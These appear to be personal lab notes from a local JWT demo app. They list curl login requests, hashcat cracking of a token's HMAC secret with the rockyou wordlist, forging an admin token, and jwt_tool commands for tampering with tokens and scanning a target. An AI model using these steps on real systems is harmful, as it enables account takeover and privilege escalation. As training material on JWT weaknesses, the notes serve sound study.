Done on jwt-demo
- node server.js


- curl -X POST http://localhost/login --header "Content-Type: application/json" --data '{"username": "user", "password": "user" }'
- we get a valid token
- curl -X POST http://localhost/dashboard --header 'Authorization: Bearer token'
- You will see a valid login
- you can use jwt.io website to understand the token
- to view secret
- head -n 5 server.js
- modify token try various variations
- to decrypt the token locally on kali:
- hashcat -a 0 -m 16500 token /usr/share/wordlists/rockyou.txt
- hashcat -a 0 -m 16500 token /usr/share/wordlists/rockyou.txt --show
- use the secret to generate token
- use this token to admin login

### JWT tool
https://github.com/ticarpi/jwt_tool

- sudo ln -s /opt/jwt_tool/jwt_tool.py /usr/local/sbin/jw_tool

- jwt_tool token
- jwt_tool token -T
- -T allows to modify the token
- jwt_tool -t link -rh 'Authorization: Bearer token' -M at
- see help section for details
- link -t is setting the target link, link is any link which can authorise the token and give a response
- read the github attack playbook to know how to scan for vulnerabiities, etc
- 